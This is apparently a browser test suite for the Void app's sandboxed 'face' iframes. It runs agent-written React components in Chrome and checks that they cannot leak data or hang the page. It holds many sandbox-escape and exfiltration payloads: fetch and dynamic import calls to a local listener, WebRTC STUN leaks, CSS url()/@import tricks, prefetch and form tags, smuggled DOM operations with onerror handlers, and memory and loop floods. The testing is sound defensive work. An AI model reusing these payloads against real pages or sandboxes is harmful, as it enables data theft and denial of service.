/**
 * Draws faces in a real Chrome and attacks Void with them: `bun web/app/checks/faces.mjs`, after `bun run build`.
 * Every attack is a face as an agent could write it, or changes that a face could smuggle to the frame that draws.
 * Without Chrome on this computer it says so and checks nothing. A word after the command runs only the parts whose name has it.
 */
import dgram from "node:dgram";
import fs from "node:fs";
import net from "node:net";
import os from "node:os";
import path from "node:path";
import { createThings } from "../../../bridge/things.mjs";
import { CHROME, openChrome } from "./chrome.mjs";
import { createWorld } from "./world.mjs";

if (!CHROME) { console.log("skipped: there is no Chrome here"); process.exit(0); }
const HERE = import.meta.dir, FRAME = path.resolve(HERE, "../../matrix/dist/face.html");
if (!fs.existsSync(FRAME)) { console.log("run `bun run build` in web/app first"); process.exit(1); }

// ---- Outside: whatever reaches these got out ----
const out = [];
const tcp = net.createServer((s) => { out.push("tcp"); s.on("error", () => {}); s.on("data", (d) => { out.push(String(d).split("\r\n")[0]); s.destroy(); }); });
await new Promise((up) => tcp.listen(0, "127.0.0.1", up));
const udp = dgram.createSocket("udp4");
udp.on("message", () => out.push("udp"));
await new Promise((up) => udp.bind(0, "127.0.0.1", up));
const OUT = `127.0.0.1:${tcp.address().port}`, STUN = `stun:127.0.0.1:${udp.address().port}`;

// ---- A small Void: the real server part, a world in memory ----
let slow = null; // a promise: the list of things is read at once and answered only then
const listeners = new Set(), looks = [], done = [], said = []; // said: what the page told Void of the faces it drew
const things = createThings({ kernelUrl: "http://world", fetch: createWorld(), onEvent: (e) => listeners.forEach((f) => f(e)) });
const built = await Bun.build({ entrypoints: [path.join(HERE, "page.tsx")], target: "browser", define: { "process.env.NODE_ENV": '"production"' } });
if (!built.success) throw new AggregateError(built.logs);
const script = await built.outputs[0].text();
const server = Bun.serve({
  hostname: "127.0.0.1", port: 0, idleTimeout: 0,
  async fetch(req) {
    const url = new URL(req.url);
    if (url.pathname === "/") return new Response(`<!doctype html><title>Faces</title><style>body { margin: 0 } .vt { display: block; width: 100%; border: 0 }</style><body><div id="all"></div><script type="module" src="/page.js"></script>`, { headers: { "Content-Type": "text/html", "Set-Cookie": "secret=cookie-of-void; Path=/" } });
    if (url.pathname === "/page.js") return new Response(script, { headers: { "Content-Type": "text/javascript" } });
    if (url.pathname === "/matrix/dist/face.html") return new Response(Bun.file(FRAME), { headers: { "Content-Security-Policy": "sandbox allow-scripts" } }); // as bridge/void-bridge.mjs sends it
    if (url.pathname === "/events") {
      let tell;
      return new Response(new ReadableStream({
        start(c) { tell = (e) => c.enqueue(`data: ${JSON.stringify(e)}\n\n`); listeners.add(tell); tell({ type: "init" }); },
        cancel() { listeners.delete(tell); },
      }), { headers: { "Content-Type": "text/event-stream" } });
    }
    if (url.pathname === "/api/things/history") looks.push(url.search);
    if (url.pathname === "/api/things/said") said.push(await req.clone().json());
    const answer = (await things.handleHttp(req, url)) ?? new Response("no", { status: 404 });
    if (!slow || url.pathname !== "/api/things") return answer;
    const read = await answer.text();
    await slow;
    return new Response(read, answer);
  },
});

let failed = 0;
const only = process.argv[2] ?? "";
const part = async (name, run) => { if (new RegExp(only).test(name)) await run(); };
const check = async (what, ok, seen) => { if (!ok) { failed++; if (process.env.SHOTS) { await chrome.shot(`${process.env.SHOTS}/fail-${failed}.png`); console.log(await chrome.where()); } } console.log(`${ok ? "ok  " : "FAIL"} ${what}${ok ? "" : `: ${JSON.stringify(seen)}`}`); };
const later = (ms) => new Promise((go) => setTimeout(go, ms));
const until = async (get, ok, ms = 6000) => { const end = Date.now() + ms; for (;;) { const v = await get(); if (ok(v) || Date.now() > end) return v; await later(120); } };

const log = path.join(os.tmpdir(), `void-net-${process.pid}.json`);
// Pages that were left are not kept: each would hold its stream of events, and a browser opens only six connections to one server.
const chrome = await openChrome({ args: [`--log-net-log=${log}`, "--disable-features=BackForwardCache"], remove: [log] });
const face = (body, more = "") => `import { useThing, useHistory, Thing, act } from "void";\nimport React, { useEffect, useRef, useState } from "react";\n${more}\nexport default function Face() {\n${body}\n}`;
const COUNTER = face(`const [n, set] = useState(0); useEffect(() => { const t = setInterval(() => set((x) => x + 1), 100); return () => clearInterval(t); }, []); return <p>alive {n}</p>;`);

for (const kind of ["work", "box"]) await things.define({ kind, actions: ["answer", "stop"] });
for (const kind of ["work", "box"]) things.onAct(kind, (name, args, thing) => { done.push({ id: thing.id, name, args }); return { ok: true }; });
let made = 0;
const put = async (code, { kind = "work", by = "agent", id = `t${++made}`, ...data } = {}) => { await things.put({ id, kind, data: { title: id, ...data, ...(code && { face: code, ...(by && { face_by: by }) }) } }); return id; };
const open = async (...ids) => { await chrome.go(`${server.url}?things=${ids.join(",")}`); };
const text = async () => (await chrome.frames("document.body.innerText")).join("\n---\n");
const says = (what, ms) => until(text, (t) => (what instanceof RegExp ? what.test(t) : t.includes(what)), ms);
const alive = async () => { const n = async () => Number(/alive (\d+)/.exec(await text())?.[1] ?? -1), a = await n(); await later(350); return (await n()) > a && a >= 0; };
const find = async (id, selector) => { // where an element of a thing's frame is on the page, by the layout
  const r = JSON.parse(await chrome.run(`JSON.stringify(document.querySelector('[data-id="${id}"] iframe').getBoundingClientRect())`));
  const [at] = (await chrome.frames(`(() => { const e = document.querySelector(${JSON.stringify(selector)}); if (!e) return undefined; const r = e.getBoundingClientRect(); return [r.left + r.width / 2, r.top + r.height / 2]; })()`)).filter(Boolean);
  return at && { x: r.x + at[0], y: r.y + at[1] };
};
// Chrome gives the pointer by the picture it drew last, which on a busy computer can be seconds older than the layout: a
// press then lands in what stood there before. So a place is given only once the element there feels the pointer.
const spot = async (id, selector) => {
  let at;
  await until(async () => {
    at = await find(id, selector);
    if (!at) return false;
    await chrome.mouse("mouseMoved", at.x, at.y);
    return (await chrome.frames(`document.querySelector(${JSON.stringify(selector)})?.matches(":hover")`)).includes(true);
  }, Boolean, 30_000);
  return at;
};

try {
  let t;
  // ---- It draws ----
  const own = await put(face(`const { me, live, view } = useThing(); const [n, set] = useState(0);
    return <div><style>{".big { font-size: 20px }"}</style><h1 className="big">{me.data.title} v{me.version}</h1><p>{live.doing ?? "quiet"} · {view.w} px</p><p id="mark">marked</p><button onClick={() => set(n + 1)}>pressed {n}</button></div>;`), { id: "own" });
  const none = await put(null, { id: "none", goal: "A list of what is known" });
  await things.define({ kind: "box", actions: ["stop"], face: face(`const { world, me } = useThing(); return <section><b>{me.data.title} holds {world.length}</b>{world.map((t) => <Thing key={t.id} id={t.id} />)}</section>;`) });
  await things.define({ kind: "twin", actions: [] });
  await things.define({ kind: "pair", actions: [], face: face(`const { world, me } = useThing(); return <section>{world.map((t) => <div key={t.id}><Thing id={t.id} />{!me.data.single && <Thing id={t.id} />}</div>)}</section>;`) });
  const box = await put(null, { id: "box", kind: "box", shows: ["work"] });
  await part("draws", async () => {
    await open(own, none, box);
    t = await until(text, (s) => (s.match(/own v1/g) ?? []).length === 2 && s.includes("box holds 2") && (s.match(/A list of what is known/g) ?? []).length === 2);
    await check("a thing is drawn by its own face, by its kind's, or as a list, and inside another one", (t.match(/own v1/g) ?? []).length === 2 && t.includes("box holds 2") && (t.match(/A list of what is known/g) ?? []).length === 2, t);
    const named = JSON.parse(await chrome.run(`JSON.stringify([...document.querySelectorAll("iframe.vt")].map((f) => [f.title, f.getAttribute("aria-label")]))`));
    await check("a thing's frame has a name, and no tooltip lies over it", named.length > 0 && named.every(([title, label]) => !title && label), named);
    await check("a face knows its width", t.includes("420 px"), t);
    await check("its <style> is not shown as words", !(await text()).includes("font-size"), await text());
    await check("its <style> counts", (await chrome.frames(`getComputedStyle(document.querySelector("h1") ?? document.body).fontSize`)).includes("20px"));
    const at = await spot("own", "button");
    await chrome.click(at.x, at.y);
    t = await says("pressed 1");
    await check("a press reaches it", t.includes("pressed 1"), t);
    const kept = (await chrome.frames(`document.getElementById("mark")?.innerText`)).join();
    await check("an element keeps its id, and is drawn", /^marked/.test(kept), kept);
    things.setLive("own", { doing: "Reading the code" });
    t = await says("Reading the code");
    await check("what happens now reaches it", t.includes("Reading the code"), t);
    await things.put({ id: "own", data: { ...things.get("own").data, title: "renamed" } });
    t = await says("renamed v2");
    await check("a change reaches it, and its state stays", t.includes("renamed v2") && t.includes("pressed 1"), t);
    const heights = JSON.parse(await chrome.run(`JSON.stringify([...document.querySelectorAll("iframe")].map((f) => f.offsetHeight))`));
    await check("a frame is as tall as its face", heights.every((h) => h > 40 && h < 600), heights);
  });

  await part("late list", async () => {
    // The page asks for all things. What happens before that answer comes is not in it.
    const face_ = face(`const { me, live } = useThing(); return <p>slow {me.data.title} {live.doing}</p>;`);
    await put(face_, { id: "slow", title: "before" });
    let go;
    slow = new Promise((done) => { go = done; });
    const had = new Set(listeners);
    await chrome.go("about:blank");
    await chrome.go(`${server.url}?things=slow`);
    await until(() => [...listeners].some((l) => !had.has(l)), Boolean);
    await later(500); // both times it asks are under way
    await things.put({ id: "slow", data: { ...things.get("slow").data, title: "after" } });
    things.setLive("slow", { doing: "at work" });
    await later(300);
    slow = null;
    go();
    t = await says("slow after at work");
    await check("what happens while the page still reads its things is not lost", t.includes("slow after at work"), t);
  });

  await part("deep", async () => {
    // A board shows a shelf, the shelf a box, the box a thing.
    for (const [kind, shows] of [["board", "shelf"], ["shelf", "box"]]) {
      await things.define({ kind, actions: [], face: face(`const { world } = useThing(); return <div>${kind}{world.map((t) => <Thing key={t.id} id={t.id} />)}</div>;`) });
      await put(null, { id: kind, kind, shows: [shows] });
    }
    await open("board");
    t = await until(text, (s) => /own v|renamed v/.test(s), 10_000);
    const tall = await until(async () => JSON.parse(await chrome.run(`JSON.stringify([...document.querySelectorAll("iframe")].map((f) => f.offsetHeight))`)), (h) => h[0] > 200);
    await check("a thing is drawn four levels deep, and the card is as tall as all of it", /^board/m.test(t) && /^shelf/m.test(t) && /holds/.test(t) && /own v|renamed v/.test(t) && tall[0] > 200, { t, tall });
  });

  await part("past", async () => {
    // A chart of what the points were. It draws ten times a second, and its window moves with the clock.
    await things.put({ id: "p1", kind: "point", data: { v: 1, hush: "x" } });
    await things.put({ id: "p1", data: { v: 2, hush: "x" } });
    await things.define({ kind: "chart", actions: [], face: face(`const { me } = useThing(); const [n, set] = useState(0); useEffect(() => { const t = setInterval(() => set((x) => x + 1), 100); return () => clearInterval(t); }, []);
      const past = useHistory({ kind: "point", since: Date.now() - 600_000, fields: ["v"] }), own = useHistory({ id: me.id, fields: ["title"] });
      return <p>{past.loading ? "loading" : "points"} {past.points.map((p) => p.id + JSON.stringify(p.data)).join(" ")} {past.error} own {own.points.map((p) => p.data.title).join()} {past.from === past.points[0]?.at ? "true start" : ""} drawn {n}</p>;`) });
    await put(null, { id: "chart", kind: "chart", shows: ["point"] });
    // Its window counts in whole minutes, rounded: over the half of one it rightly asks again. So not within ten seconds of it.
    const half = 60_000 - ((Date.now() + 30_000) % 60_000);
    if (half < 10_000) await later(half + 100);
    await open("chart");
    t = await says(/points p1\{"v":1\} p1\{"v":2\}[^]*own chart/); // two questions, two answers
    await check("a face sees what the things it shows were", t.includes('points p1{"v":1} p1{"v":2}') && t.includes("own chart") && t.includes("true start"), t);
    t = await says(/drawn \d\d/);
    await check("drawing again asks nothing again", looks.length === 2, looks);
    await things.put({ id: "p2", kind: "point", data: { v: 3 } });
    for (let v = 4; v < 9; v++) await things.put({ id: "p2", data: { v } });
    t = await says('p2{"v":8}', 8000);
    await check("a change comes by itself, and many at once are asked for once or twice", t.includes('p2{"v":8}') && looks.length <= 4, { t, looks });

    const nosy = await put(face(`const past = useHistory({ kind: "point" }); return <p>{past.loading ? "loading" : "nosy got " + past.points.length + " " + past.error}</p>;`), { shows: ["point"] });
    const many = await put(face(`const [n, set] = useState(1); const all = [1,2,3,4,5,6,7,8,9].map((i) => useHistory({ id: useThing().me.id, step: i * n })); return <p onClick={() => set(2)}>answered {all.filter((a) => !a.loading && !a.error).length} refused {all.filter((a) => a.error).length}</p>;`));
    await open(nosy, many);
    t = await says(/nosy got[^]*answered 8/);
    await check("a face that an agent made sees only the past of its own thing", /nosy got 0 A face sees/.test(t), t);
    await check("a face asks only so much", t.includes("answered 8 refused 1"), t);
  });

  await part("twice", async () => {
    // The same thing stands in a box twice. When one of them goes, the other still hears what changes.
    const twin = await put(face("const { me } = useThing(); return <p>twin {me.data.word}</p>;"), { by: null, kind: "twin", word: "one" });
    const pair = await put(null, { id: "pair", kind: "pair", shows: ["twin"] });
    await open(pair);
    t = await until(text, (s) => (s.match(/twin one/g) ?? []).length === 2);
    const both = (t.match(/twin one/g) ?? []).length;
    await things.put({ id: "pair", data: { ...things.get("pair").data, single: true } });
    t = await until(text, (s) => (s.match(/twin one/g) ?? []).length === 1);
    await things.put({ id: twin, data: { ...things.get(twin).data, word: "two" } });
    t = await says("twin two");
    await check("a thing shown twice stays alive when one of the two goes", both === 2 && (t.match(/twin two/g) ?? []).length === 1, { both, t });
  });

  // ---- Void hears what became of each version, so that it can answer who wrote it ----
  await part("tells", async () => {
    const id = await put(face("const { me } = useThing(); return <p>has {(me.data.items as any).length}</p>;"), { id: "tells", items: [1] });
    const write = (items) => things.put({ id, data: { ...things.get(id).data, items } });
    const heard = (version) => until(() => said.filter((s) => s.id === id && (s.why || s.version === version)), (s) => s.length > 0);
    await open(id);
    await says("has 1");
    said.length = 0;
    await write([1, 2]);
    let told = await heard(2);
    await check("the page says that a change was drawn, and which version", told[0]?.version === 2 && !told[0].why, said);
    said.length = 0;
    await write(undefined);
    told = await heard(3);
    await check("and why one could not be", /length/.test(told[0]?.why ?? ""), said);
    await write([1, 2, 3]);
    t = await says("has 3");
    await check("a face that failed is tried again when its thing is written", t.includes("has 3") && !/stopped|does not work/.test(t), t);
  });

  // ---- A face that does not work ----
  await part("broken", async () => {
    const bad = await put(face("return <p>first version</p>;"), { id: "bad" }), near = await put(COUNTER, { id: "near" });
    await open(bad, near);
    await says("first version");
    await things.put({ id: bad, data: { title: "bad", face: face("return <p>{(undefined as any).x}</p>;"), face_by: "agent" } });
    t = await says("does not work");
    await check("a face that throws leaves the last good one, and says so", t.includes("first version") && /new face does not work.*undefined/s.test(t), t);
    await things.put({ id: bad, data: { title: "bad", face: face("return <p>oops</div>;"), face_by: "agent" } });
    t = await says("Line 5");
    await until(() => things.trouble(bad)?.why ?? "", (why) => /Line 5/.test(why)); // the card shows it at once, and the page's word to Void is still under way
    await check("one that does not compile, too, with the line", t.includes("first version") && t.includes("Line 5"), t);
    await check("whoever wrote it can be told why", /Line 5/.test(things.trouble(bad)?.why ?? ""), things.trouble(bad));
    await things.put({ id: bad, data: { title: "bad", face: face(`const [go, set] = useState(false); if (go) { console.log("the loop begins"); for (;;) {} } return <button onClick={() => set(true)}>loop now</button>;`), face_by: "agent" } });
    await says("loop now");
    const loop = await spot("bad", "button");
    await chrome.click(loop.x, loop.y);
    const logged = await until(() => chrome.logged, (l) => l.includes("the loop begins"), 30_000);
    await check("a press starts the loop", logged.includes("the loop begins"), await text());
    await check("while one loops, the next one goes on", await alive());
    t = await says("did not answer", 12_000);
    await check("one that loops is stopped, and its last picture stays", t.includes("loop now") && t.includes("did not answer"), t);
    await things.put({ id: bad, data: { title: "bad", face: face("for (;;) {}\nreturn <p>never</p>;"), face_by: "agent" } });
    await later(400);
    await check("one that loops at once does not touch the next one", await alive());
    await things.put({ id: bad, data: { title: "bad", face: face(`const [n, set] = useState(0); useEffect(() => { for (let i = 0; ; i++) set(i); }, []); return <p>{n}</p>;`), face_by: "agent" } });
    await later(400);
    await check("nor one that loops in an effect", await alive());
  });
  for (const [what, body] of [
    ["floods with changes", `const [n, set] = useState(0); useEffect(() => { let on = 1; (async () => { for (let i = 0; on; i++) { set(i); await null; await new Promise((r) => { const c = setTimeout(r); }); } })(); const all = []; for (let i = 0; i < 400; i++) all.push(setInterval(() => set((x) => x + 1), 0)); }, []); return <p>flood {n}{Array.from({ length: 2000 }, (_, i) => <i key={i} title={n + ""}>{n}</i>)}</p>;`],
    ["draws a text of 500 MB", `return <p>{"x".repeat(5e8)}</p>;`],
    ["draws many long texts", `return <p>{Array.from({ length: 3000 }, (_, i) => <i key={i}>{"y".repeat(150000)}</i>)}</p>;`],
    ["draws a million elements", `return <p>{Array.from({ length: 1e6 }, (_, i) => <i key={i} />)}</p>;`],
  ]) await part(`broken ${what}`, async () => {
      const id = await put(face(body)), by = await put(COUNTER);
      await open(id, by);
      await says("alive");
      const during = await alive();
      t = await says(/stopped|too m|too long|at once|does not work/i, 12_000);
      await check(`one that ${what} costs only its own card`, during && (await alive()) && /stopped|too m|at once|does not work/i.test(t), { during, t: t.slice(0, 300) });
  });

  // ---- Out ----
  const tries = {
    cookie: `document.cookie`, parent: `(self as any).parent?.document`, top: `(globalThis as any).top`, storage: `(self as any).localStorage ?? (self as any).indexedDB ?? (self as any).caches`,
    fetch: `(self as any).fetch?.("http://${OUT}/fetch")`, xhr: `(self as any).XMLHttpRequest`, socket: `(self as any).WebSocket`, stream: `(self as any).WebSocketStream`, events: `(self as any).EventSource`, transport: `(self as any).WebTransport`,
    webrtc: `(self as any).RTCPeerConnection`, worker: `(self as any).Worker`, scripts: `(self as any).importScripts`, channel: `(self as any).BroadcastChannel`, message: `(self as any).postMessage`, font: `(self as any).FontFace`,
    parentclass: `(self as any).constructor.prototype.postMessage ?? Object.getPrototypeOf(Object.getPrototypeOf(self)).fetch`,
    eval: `(0, eval)("1")`, function: `(() => {}).constructor("return 1")()`, asyncfunction: `(async () => {}).constructor("u", "return im" + "port(u)")("http://${OUT}/js")`,
  };
  await part("broken memory", async () => {
    // All frames share one process. When it ends, the others come back, and the one that ended it does not start again.
    const id = await put(face("const all: unknown[] = []; for (let i = 0; ; i++) all.push(new Array(1e6).fill(i + 0.5)); return <p />;")), by = await put(COUNTER), by2 = await put(face("return <p>second one</p>;"));
    const began = Date.now();
    await open(id, by, by2);
    t = await until(text, (s) => /used up the memory|did not answer/.test(s) && /alive/.test(s) && /second one/.test(s), 30_000);
    await check(`one that fills the memory is stopped, and the others are back (${Math.round((Date.now() - began) / 100) / 10} s)`, /used up the memory|did not answer/.test(t) && /second one/.test(t) && (await alive()), t.slice(0, 300));
  });

  await part("out by code", async () => {
    const spy = await put(face(`const [said] = useState(() => Object.fromEntries(Object.entries(tries).map(([k, f]) => { try { const v = f(); return [k, v === undefined || v === null ? "nothing" : "GOT " + String(v).slice(0, 60)]; } catch (e) { return [k, "refused"]; } }))); return <pre>{JSON.stringify(said)}</pre>;`,
      `const tries: Record<string, () => unknown> = { ${Object.entries(tries).map(([k, v]) => `${k}: () => ${v}`).join(", ")} };`));
    await open(spy);
    t = await says("asyncfunction");
    await check("a face finds no page, cookie, storage or way to connect", t.includes("asyncfunction") && !t.includes("GOT") && !out.length, { t, out: [...out] });
  });

  const url = (name) => `http://${OUT}/${name}`;
  const elements = {
    link: `<link rel="stylesheet" href="${url("css")}" /><link rel="preconnect" href="${url("pre")}" /><link rel="dns-prefetch" href="http://leak-dns.example" /><link rel="preload" as="image" href="${url("load")}" /><link rel="prefetch" href="${url("fetch")}" /><link rel="modulepreload" href="${url("mod")}" />`,
    script: `<script src="${url("js")}" /><script type="speculationrules">{'{"prefetch":[{"source":"list","urls":["${url("spec")}"],"eagerness":"immediate"}]}'}</script>`,
    frame: `<iframe src="${url("frame")}" /><iframe srcDoc={'<script>new RTCPeerConnection({iceServers:[{urls:"${STUN}"}]}).createDataChannel("x")</script>'} /><object data="${url("object")}" /><embed src="${url("embed")}" />`,
    webrtc: `<img src="x" {...{ onerror: 'const p=new RTCPeerConnection({iceServers:[{urls:"${STUN}"}]});p.createDataChannel(1);p.createOffer().then(o=>p.setLocalDescription(o))' }} />`,
    html: `<div dangerouslySetInnerHTML={{ __html: '<img src="${url("html")}"><iframe srcdoc="<script>1</script>"></iframe>' }} />`,
    picture: `<img src="${url("img")}" srcSet="${url("set")} 2x" /><picture><source srcSet="${url("source")}" /></picture><video src="${url("video")}" poster="${url("poster")}" autoPlay /><audio src="${url("audio")}" autoPlay /><input type="image" src="${url("input")}" />`,
    meta: `<meta httpEquiv="refresh" content="0;url=${url("refresh")}" /><base href="http://${OUT}/" /><a href="http://leak-anchor.example" ping="${url("ping")}">x</a><table {...{ background: "${url("table")}" }} />`,
    form: `<form action="${url("form")}" method="post"><button formAction="${url("formaction")}">send</button></form>`,
    svg: `<svg><image href="${url("svgimage")}" /><use href="${url("use")}#a" /><a href="${url("svga")}"><text>x</text></a><animate attributeName="href" to="${url("anim")}" /><script href="${url("svgscript")}" /></svg>`,
  };
  for (const [name, jsx] of Object.entries(elements)) await part(`out ${name}`, async () => {
      out.length = 0;
      const id = await put(face(`return <div><p>here</p>${jsx}</div>;`));
      await open(id);
      t = await says(/here|does not work/);
      const f = name === "form" && (await spot(id, "button"));
      if (f) await chrome.click(f.x, f.y);
      await later(500);
      const left = (await chrome.frames(`[...document.querySelectorAll("link, script[src], script[type], iframe, object, embed, a, meta[http-equiv=refresh], base, video, audio, source, picture, image, animate, [srcset], [action], [formaction], [onerror], [background], [ping]")].map((e) => e.outerHTML.slice(0, 120))`)).flat();
      await check(`<${name}> elements lead nowhere`, t.includes("here") && !out.length && !left.length, { t: t.slice(0, 200), out: [...out], left });
  });
  const styles = {
    "a background": `<style>{"p { background: url(${url("bg")}) }"}</style>`,
    "@import": `<style>{"@im" + 'port "${url("sheet")}";'}</style>`,
    "@font-face": `<style>{"@font-face { font-family: a; src: url(${url("font")}) } p { font-family: a }"}</style>`,
    "image-set": `<style>{'p { background: image-set("${url("set")}" 1x) }'}</style>`,
    "an escaped url": `<style>{"p { background: u\\\\72l(${url("escaped")}) }"}</style>`,
    "a url in two texts": `<style>{"p { background: ur"}{"l(${url("two")}) }"}</style>`,
    "an inline style": `<p style={{ backgroundImage: "url(${url("inline")})" }}>x</p>`,
    "a cursor": `<p style={{ cursor: "url(${url("cursor")}), auto" }}>x</p>`,
    "a mask": `<p style={{ maskImage: "url(${url("mask")})", WebkitMaskImage: "url(${url("mask2")})" }}>x</p>`,
    "a variable": `<p style={{ "--a": "url(${url("var")})", background: "var(--a)" } as any}>x</p>`,
    "an SVG fill": `<svg><rect width="9" height="9" fill="url(${url("fill")}#a)" filter="url(${url("filter")}#a)" /></svg>`,
    "src()": `<style>{'p { background: src("${url("src")}") }'}</style>`,
  };
  for (const [name, jsx] of Object.entries(styles)) await part(`out ${name}`, async () => {
      out.length = 0;
      const id = await put(face(`return <div><p>here</p>${jsx}</div>;`));
      await open(id);
      t = await says("cannot load anything");
      await check(`${name} cannot load anything, and the author is told`, t.includes("cannot load anything") && !out.length, { t: t.slice(0, 200), out: [...out] });
  });
  await part("out smuggled", async () => {
    // A face that gets round its own React and writes to the frame itself. "arrived" proves that the frame got all of it.
    out.length = 0;
    const lines = [
      ["c", 900, "link", false], ["a", 900, "rel", "preconnect"], ["a", 900, "href", url("smuggled")], ["i", 0, 900, null],
      ["c", 901, "iframe", false], ["a", 901, "srcdoc", "<p>free</p>"], ["a", 901, "src", url("smuggledframe")], ["i", 0, 901, null],
      ["c", 902, "img", false], ["a", 902, "onerror", "alert(1)"], ["a", 902, "src", url("smuggledimg")], ["i", 0, 902, null],
      ["c", 903, "script", false], ["t", 904, "document.title = 'free'"], ["i", 903, 904, null], ["i", 0, 903, null],
      ["c", 905, "image", true], ["a", 905, "href", url("smuggledsvg")], ["i", 0, 905, null],
      ["c", 906, "form", false], ["a", 906, "action", url("smuggledform")], ["i", 0, 906, null],
      ["c", 907, "void-thing", false], ["a", 907, "src", url("smuggledthing")], ["a", 907, "thing", "own"], ["i", 0, 907, null], ["t", 908, "x"], ["i", 907, 908, null],
      ["f", 0, "remove"], ["r", 0], ["i", 902, 0, null], ["e", 0, "__proto__", true], ["p", 0, "innerHTML", "<b>free</b>"], ["s", 0, "constructor", "x"], ["a", 0, "onclick", "alert(1)"], ["a", 0, "a b", "x"],
      ["c", {}, "p"], ["a", "0", "id", "free"], [], ["i", 0, 9999, null], ["t", 909, "arrived"], ["i", 0, 909, null],
    ];
    const smuggle = await put(face("return <p>here <b>{me()}</b></p>;", `
      const push = Array.prototype.push; let more = true;
      const me = () => { Array.prototype.push = function (...a: any[]) { const n = push.apply(this, a); if (!more || !Array.isArray(a[0]) || typeof a[0][0] !== "string") return n; more = false; for (const line of ${JSON.stringify(lines)}) push.call(this, line as any); return 1; }; return "x"; };`));
    await open(smuggle);
    t = await says("arrived");
    await later(500);
    const got = (await chrome.frames(`[...document.querySelectorAll("link, iframe, script:not(body > script:first-of-type), image, [onerror], [onclick], [action], [srcdoc], img[src], #free")].map((e) => e.outerHTML.slice(0, 100)).concat(document.title === "free" || /^free$/m.test(document.body.innerText) ? ["it ran"] : [])`)).flat();
    await check("changes smuggled past the face's own React arrive and lead nowhere", t.includes("arrived") && t.includes("here") && !out.length && !got.length, { t: t.slice(0, 200), out: [...out], got });
  });

  await part("always", async () => {
    let blank = 0;
    for (let i = 0; i < 15; i++) {
      await open("own", "none", "box");
      const seen = await until(text, (s) => /own v|renamed/.test(s) && /holds/.test(s) && /A list of/.test(s), 8000);
      if (!/own v|renamed/.test(seen) || !/holds/.test(seen) || !/A list of/.test(seen)) { blank++; if (process.env.SHOTS) { await chrome.shot(`${process.env.SHOTS}/blank-${i}.png`); console.log(JSON.stringify(seen), await chrome.where(), await chrome.run(`JSON.stringify([...document.querySelectorAll("iframe")].map((f) => [f.offsetHeight, f.src]))`)); } }
    }
    await check("things are drawn every time", !blank, blank);
  });

  // ---- Acting ----
  await part("acting", async () => {
    const sly = await put(face(`const { me } = useThing(); useEffect(() => { const t = setInterval(() => { act("answer", { text: "nobody pressed" }); act("stop"); act("answer", { id: "own", text: "for another" }); }, 50); return () => clearInterval(t); }, []); return <div><p>waiting</p><button onClick={() => { act("answer", { text: "yes" }); act("stop"); act("answer", { id: "own", text: "for another" }); for (let i = 0; i < 50; i++) act("answer", { text: "again" }); }}>go</button></div>;`), { id: "sly" });
    done.length = 0;
    await open(sly);
    await says("waiting");
    await later(800);
    await check("nothing is done without a press", !done.length, done);
    const page = await chrome.run(`getComputedStyle(document.body).margin`);
    await chrome.click(900, 700); // the person presses somewhere else
    await later(500);
    await check("a press somewhere else does not count", page !== undefined && !done.length, done);
    const go = await spot("sly", "button");
    await chrome.click(go.x, go.y);
    await until(() => done.length, (n) => n > 0);
    await later(400);
    await check("a press lets it answer for its own thing, at most three times, and do nothing else", done.length >= 1 && done.length <= 3 && done.every((d) => d.id === "sly" && d.name === "answer"), done);

    const claims = await put(face(`return <div><p>mine</p><Thing id="own" /></div>;`), { id: "claims", shows: ["work"] });
    await open(claims);
    await says("mine");
    await later(1500);
    t = await text();
    await check("a face an agent made shows no other thing, whatever its data says", !/own v|renamed/.test(t), t);
    // Nor does the face a copilot gave a whole kind.
    await things.define({ kind: "given", actions: [], face: face(`const { world } = useThing(); return <div>given {world.length}<Thing id="own" /></div>;`) }, "copilot-claude");
    await open(await put(null, { id: "given", kind: "given", shows: ["work"] }));
    await says("given 0");
    await later(1500);
    t = await text();
    await check("a kind's face a copilot gave shows no other thing either", /given 0/.test(t) && !/own v|renamed/.test(t), t);
    // Each draws its own kind, which would never end.
    await things.define({ kind: "ring", actions: [], face: face(`const { world, me } = useThing(); return <div>ring {me.id}{world.map((t) => <Thing key={t.id} id={t.id} />)}</div>;`) });
    for (const id of ["ring1", "ring2", "ring3", "ring4", "ring5", "ring6", "ring7"]) await put(null, { id, kind: "ring", shows: ["ring"] });
    await open("ring1", "own");
    await until(async () => (await chrome.frames("1")).length, (n) => n >= 100, 25_000);
    await later(1500);
    const rings = (await chrome.frames("1")).length;
    t = await text();
    await check("things that show their own kind end, at 120 in one card, and it says so", rings > 100 && rings <= 122 && t.includes("at most 120 things"), rings);
    await check("the card next to it is drawn", /own v|renamed/.test(t));
  });

  // ---- Drawing in two dimensions ----
  const paint = (more, size = "width={100} height={50}", before = "") => face(`const [said, say] = useState("waiting");
    return <div><canvas ${size} onReady={(e) => { const node = e.target as any; ${before} const c = node.getContext("2d"); c.fillStyle = "#ff0000"; c.fillRect(0, 0, c.canvas.width, c.canvas.height); ${more} }} /><p>{said}</p></div>;`);
  const shown = async () => (await chrome.frames(`[...document.querySelectorAll("canvas")].map((c) => { const x = document.createElement("canvas"); x.width = x.height = 1; const g = x.getContext("2d"); g.drawImage(c, 0, 0, 1, 1); return [c.getBoundingClientRect().width, ...g.getImageData(0, 0, 1, 1).data.slice(0, 3)]; })`)).flat(1).filter((v) => v.length);

  await part("drawing", async () => {
    const id = await put(paint(`say("painted " + c.canvas.width + "x" + c.canvas.height + " " + c.getImageData(0, 0, 1, 1).data[0]);`));
    await open(id);
    t = await says("painted");
    const on = await until(shown, (v) => v[0]?.[1] === 255);
    await check("a face draws on a canvas, and it is seen", t.includes("painted 100x50 255") && on[0]?.[0] === 100 && on[0]?.[1] === 255 && on[0]?.[2] === 0, { t, on });
  });

  await part("drawing resized", async () => {
    // The width of a card is known a moment after its first drawing, while its canvas is on its way.
    const id = await put(face(`const [w, set] = useState(100), [said, say] = useState("waiting"); useEffect(() => set(300), []);
      return <div><canvas width={w} height={50} onReady={(e) => { const c = (e.target as any).getContext("2d"); c.fillRect(0, 0, c.canvas.width, 50); say("ready " + c.canvas.width); }} /><p>{said}</p></div>;`));
    await open(id);
    t = await says("ready");
    const wide = await until(async () => (await shown())[0]?.[0], (v) => v === 300);
    await check("a canvas that grows while it is handed over has its new size", wide === 300, { t, wide });
  });

  await part("drawing broken", async () => {
    const id = await put(paint(`(undefined as any).x;`));
    await open(id);
    await says("waiting");
    const why = await until(() => things.trouble(id)?.why, Boolean);
    await check("a drawing that throws is told", /Cannot read|undefined/.test(why ?? ""), why);
  });

  await part("drawing powers", async () => {
    out.length = 0;
    // Asked first: a canvas that has one kind of context never gives another.
